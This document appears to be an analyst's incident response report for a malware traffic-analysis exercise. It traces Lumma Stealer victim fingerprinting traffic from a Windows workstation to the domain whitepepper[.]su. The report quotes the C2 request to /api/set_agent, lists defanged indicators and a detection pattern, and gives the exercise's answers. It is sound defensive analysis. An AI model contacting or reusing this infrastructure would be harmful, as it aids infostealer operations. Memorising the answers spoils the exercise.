# Incident Response Report: Lumma Stealer Victim Fingerprinting Analysis

| Metadata | Details |
| :--- | :--- |
| **Incident Source** | `2026-01-31-traffic-analysis-exercise.pcap` (Malware-Traffic-Analysis.net — *"Lumma in the Room-ah"*) |
| **Incident Date** | 2026-01-27 (UTC) |
| **Alert Trigger** | `ET MALWARE Lumma Stealer Victim Fingerprinting Activity` (`153[.]92[.]1[.]49`, TCP/80 at `23:05 UTC`) |
| **Malware Family** | Lumma Stealer (Infostealer) |
| **Severity** | High |
| **Tools Used** | Wireshark |

---

## 1. Executive Summary

On **January 27, 2026**, an IDS alert (`ET MALWARE Lumma Stealer Victim Fingerprinting Activity`) triggered at **23:05 UTC** for outbound HTTP traffic to `153[.]92[.]1[.]49` over TCP port `80`. Packet capture analysis traced the activity to an internal Windows workstation (`DESKTOP-ES9F3ML`, IP `10.1.21.58`, MAC `00:21:5d:c8:0e:f2`) operating within the `WIN11OFFICE` (`win11office[.]com`) Active Directory domain under user account `WIN11OFFICE\gwyatt` (**Gabriel Wyatt**).

Starting at **23:05:38 UTC**, the compromised host communicated with `whitepepper[.]su` (`153[.]92[.]1[.]49`) over both TLSv1.3 (port `443`) and HTTP (port `80`). Inspection of the HTTP stream (`tcp.stream eq 99`) confirmed that the host requested `/api/set_agent` with a unique victim identifier (`id`) and `token`. The server (`nginx/1.29.1`) returned an HTML page containing an inline JavaScript profiling script designed to collect browser and hardware telemetry (`navigator` properties, installed fonts, WebRTC, and cookie settings) and exfiltrate the fingerprint via HTTP `POST`—a hallmark anti-sandbox and victim-profiling technique used in Lumma Stealer delivery and staging campaigns.

---

## 2. Investigation Summary (Exercise Tasks)

| # | Question | Verified Answer |
| :---: | :--- | :--- |
| **1** | **IP address of the infected Windows client** | `10.1.21.58` |
| **2** | **MAC address of the infected Windows client** | `00:21:5d:c8:0e:f2` (Intel) |
| **3** | **Host name of the infected Windows client** | `DESKTOP-ES9F3ML` |
| **4** | **User account name from the infected Windows client** | `gwyatt` (`WIN11OFFICE\gwyatt`) |
| **5** | **Full name of the user from the user account** | `Gabriel Wyatt` |
| **6** | **Domain from `153[.]92[.]1[.]49` that triggered the Lumma Stealer alert** | `whitepepper[.]su` |

---

## 3. Affected Host & Environment Details

| Attribute | Value | Corroborating Evidence |
| :--- | :--- | :--- |
| **Infected Host IP** | `10.1.21.58` | HTTP/TLS (`whitepepper[.]su`), NBNS, Kerberos, SAMR |
| **Infected Host MAC** | `00:21:5d:c8:0e:f2` (`Intel_c8:0e:f2`) | Ethernet II header (`Src` matched to `10.1.21.58` in Frames `42` & `214`) |
| **Hostname** | `DESKTOP-ES9F3ML` | NBNS Registration (`DESKTOP-ES9F3ML<20>`, Frame `42`) |
| **User Account** | `gwyatt` | Kerberos `AS-REQ` (`CNameString`, Frame `214`) & SAMR (`Account Name`, Frame `39766`) |
| **User Full Name** | `Gabriel Wyatt` | SAMR `QueryUserInfo response` (`samr_UserInfo21.full_name`, Frame `39766`) |
| **AD Realm / Domain** | `WIN11OFFICE` / `win11office[.]com` | Kerberos `realm` (Frame `214`) & environment baseline |
| **Domain Controller** | `10.1.21.2` (`WIN-LU4L24X3UB7`, MAC `14:b3:1f:2d:ce:69`) | Kerberos & SAMR traffic |
| **LAN Segment / Gateway** | `10.1.21.0/24` / `10.1.21.1` | Environment baseline |

---

## 4. Attack & Activity Timeline (UTC)

| Timestamp (UTC) | Frame(s) | Stage / Protocol | Activity Description |
| :--- | :---: | :--- | :--- |
| `2026-01-27 23:04:05` | `42` | Host Baseline (`NBNS`) | Workstation `10.1.21.58` (`00:21:5d:c8:0e:f2`) broadcasts NetBIOS registration for `DESKTOP-ES9F3ML` (`<20>` / `<00>`). |
| `2026-01-27 23:04:24` | `214` | Domain Auth (`KRB5`) | User `gwyatt` authenticates via Kerberos `AS-REQ` to Domain Controller `10.1.21.2` in realm `WIN11OFFICE`. |
| `2026-01-27 23:05:38` | `24324` | Malicious Contact (`TLSv1.3`) | Host initiates TLSv1.3 handshake (`SNI=whitepepper[.]su`) to `153[.]92[.]1[.]49`. |
| `2026-01-27 23:05:39` | `24500` | Fingerprinting Stage (`HTTP`) | Host sends `GET /api/set_agent?id=3BF67EC05320C5729578BE4C0ADF174C...` to `whitepepper[.]su`; server responds with `200 OK` containing JavaScript profiling code. |
| `2026-01-27 23:05:40` | `24601`, `24614` | Telemetry Exfiltration (`HTTP`) | Browser executes the script and submits collected host/browser fingerprint data via `POST /api/set_agent...` (`1,197` bytes), followed by `GET /favicon.ico`. |
| `2026-01-27 23:05:44 – 23:05:47` | `24808`, `25242`, `25270`, `25286`, `25298` | Repeated Profiling (`TLS`/`HTTP`) | Additional TLS handshakes and a second `GET`/`POST` cycle to `whitepepper[.]su/api/set_agent...`. |
| `2026-01-27 23:05:53 – 23:05:57` | `25410`, `25432`, `25926` | Encrypted Follow-up (`TLSv1.3`) | Continued TLSv1.3 sessions from `10.1.21.58` to `whitepepper[.]su` (`153[.]92[.]1[.]49`). |
| `2026-01-27 23:06:14` | `39766` | Directory Lookup (`SAMR`) | Domain Controller `10.1.21.2` returns `QueryUserInfo response` mapping `gwyatt` to full name `Gabriel Wyatt`. |

---

## 5. Technical Analysis & Evidence

### 5.1 Alert Triage & Malicious Domain Identification

Applying the triage display filter `(http.request or tls.handshake.type == 1) and !(ssdp)` isolated anomalous outbound web traffic from `10.1.21.58` to the alert IP **`153[.]92[.]1[.]49`** resolving to **`whitepepper[.]su`**—standing out sharply against legitimate Google and Microsoft background traffic.

![Wireshark Triage Overview of Lumma Stealer Traffic](screenshots/01-lumma-overview.jpg)

---

### 5.2 Lumma Stealer Victim Fingerprinting Analysis (`tcp.stream eq 99`)

Following the HTTP stream for Frames `24500`–`24601` (`tcp.stream eq 99`) exposed the exact mechanism behind the `ET MALWARE Lumma Stealer Victim Fingerprinting Activity` signature:

```http
GET /api/set_agent?id=3BF67EC05320C5729578BE4C0ADF174C&token=842e2882df0f0a06b4ed51f12f4382e761523b&description=&agent=Chrome HTTP/1.1
Host: whitepepper[.]su
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/144.0.0.0 Safari/537.36
```

The server (`nginx/1.29.1`) replied with an HTML document (`<title>test</title>`) embedding an asynchronous JavaScript profiling routine that harvests environment attributes via `navigator` (`platform`, `userAgent`, `language`, `languages`, `cookieEnabled`, `doNotTrack`, `hardwareConcurrency`, `deviceMemory`, and `maxTouchPoints`), alongside installed system fonts (`Georgia`, `Impact`, `Lucida`, `Verdana`) and WebRTC properties. The collected fingerprint was immediately transmitted back via HTTP **`POST`** (Frame `24601`). Threat actors use this profiling to filter out automated sandboxes and uniquely track compromised endpoints prior to payload staging or data exfiltration.

![HTTP Stream 99 Showing Fingerprinting Script and Parameters](screenshots/02-http-stream-99.jpg)

---

### 5.3 Host & User Identity Corroboration

To ensure reliable attribution for incident response containment, all host and identity artifacts were corroborated directly from internal network protocols:

1. **Hostname & MAC Attribution (`(dhcp or nbns) and ip.addr == 10.1.21.58`):**
   Frame `42` (`NBNS Registration`) confirmed that IP `10.1.21.58` belongs to hostname **`DESKTOP-ES9F3ML`** (stripping the NetBIOS `<20>` Server Service suffix) and matches Ethernet II source MAC **`00:21:5d:c8:0e:f2`** (`Intel_c8:0e:f2`).

   ![NBNS Registration Confirming Hostname and MAC Address](screenshots/03-nbns-hostname.jpg)

2. **User Account & Domain Attribution (`kerberos.CNameString and ip.addr == 10.1.21.58`):**
   Frame `214` (`KRB5 AS-REQ`) confirmed active authentication for account **`gwyatt`** within Active Directory realm **`WIN11OFFICE`** against Domain Controller `10.1.21.2` (`14:b3:1f:2d:ce:69`), corroborating the exact same client IP and MAC pairing.

   ![Kerberos AS-REQ Confirming Account gwyatt and WIN11OFFICE Realm](screenshots/04-kerberos-user.png)

3. **Full Name Extraction (`SAMR` & UTF-16 Wide String Search):**
   Standard ASCII frame searches (`frame matches "(?i)wyatt"`) returned only Kerberos packets because Windows directory responses transmit user attributes in **UTF-16LE (Wide)** encoding. Clearing the display filter and searching `Packet bytes` with **`Narrow & Wide`** string matching for `wyatt` located **Frame `39766`** (`SAMR QueryUserInfo response`), revealing `Account Name: gwyatt` and `Full Name: Gabriel Wyatt`.

   ![SAMR QueryUserInfo Response Revealing Full Name Gabriel Wyatt](screenshots/05-samr-fullname.jpg)

---

## 6. Indicators of Compromise (IOCs)

> **Note:** All network indicators below have been defanged to prevent accidental interaction.

| Indicator Type | Indicator Value (Defanged) | Port / Protocol | Role / Context |
| :--- | :--- | :--- | :--- |
| **Domain** | `whitepepper[.]su` | `80 / HTTP`, `443 / TLSv1.3` | Lumma Stealer victim fingerprinting & staging domain |
| **IPv4** | `153[.]92[.]1[.]49` | `80 / TCP`, `443 / TCP` | Hosting IP for `whitepepper[.]su` (`nginx/1.29.1`) |
| **URL Path / Pattern** | `hxxp://whitepepper[.]su/api/set_agent?id=3BF67EC05320C5729578BE4C0ADF174C&token=842e2882df0f0a06b4ed51f12f4382e761523b&description=&agent=Chrome` | `80 / HTTP` | Initial GET/POST victim profiling endpoint (`tcp.stream eq 99`) |

---

## 7. MITRE ATT&CK Mapping

| Tactic | Technique ID | Technique Name | Observed Behavior |
| :--- | :--- | :--- | :--- |
| **Discovery** | `T1082` | System Information Discovery | Inline JavaScript collects OS platform, CPU cores (`hardwareConcurrency`), memory (`deviceMemory`), fonts, and browser locale. |
| **Defense Evasion** | `T1497.001` | Virtualization/Sandbox Evasion: System Checks | Victim hardware, WebRTC, and font fingerprinting performed before full staging to filter out automated analysis sandboxes. |
| **Command and Control** | `T1071.001` | Application Layer Protocol: Web Protocols | Profiling script retrieval and fingerprint submission executed over HTTP (`80`) and TLSv1.3 (`443`) to `whitepepper[.]su`. |
| **Exfiltration** | `T1041` | Exfiltration Over C2 Channel | Collected system/browser fingerprint transmitted back to `/api/set_agent` via HTTP `POST` (`Frame 24601`). |

---

## 8. Remediation & Detection Recommendations

### Immediate Containment & Eradication
1. **Isolate Compromised Endpoint:** Immediately quarantine `DESKTOP-ES9F3ML` (`10.1.21.58`, MAC `00:21:5d:c8:0e:f2`) via EDR/NAC to prevent further infostealer exfiltration or secondary payload execution.
2. **Block Malicious Infrastructure:** Block `whitepepper[.]su` and `153[.]92[.]1[.]49` across corporate firewalls, DNS resolvers, and web proxies, and search historical proxy/DNS logs for any other internal hosts that contacted these indicators.
3. **Credential Reset & Session Revocation (High Priority for Infostealers):** Because **Lumma Stealer** specifically targets browser-saved passwords, active session cookies, autofill data, and crypto/MFA extensions, immediately force a password reset and revoke all active SSO, Kerberos, and browser/cloud sessions for **Gabriel Wyatt (`WIN11OFFICE\gwyatt`)**—including any personal or third-party SaaS credentials cached in Chrome.
4. **Forensic Triage & Reimage:** Acquire Chrome history, download artifacts, and endpoint execution logs to identify the initial delivery vector (e.g., ClickFix/fake CAPTCHA, malvertising, or trojanized software), then perform a full OS reimage.

### Detection & Hunting Improvements
* **Web Proxy / IDS Monitoring:** Alert on HTTP `GET`/`POST` requests to `/api/set_agent` containing `id=`, `token=`, and `agent=` parameters, especially when directed toward high-risk TLDs such as `.su`.
* **SOC Analyst Playbook Tip:** Include **UTF-16 (`Narrow & Wide`)** string search and **`SAMR` (`QueryUserInfo`)** inspection in PCAP triage runbooks to reliably resolve Active Directory display names when LDAP traffic is encrypted or unavailable.
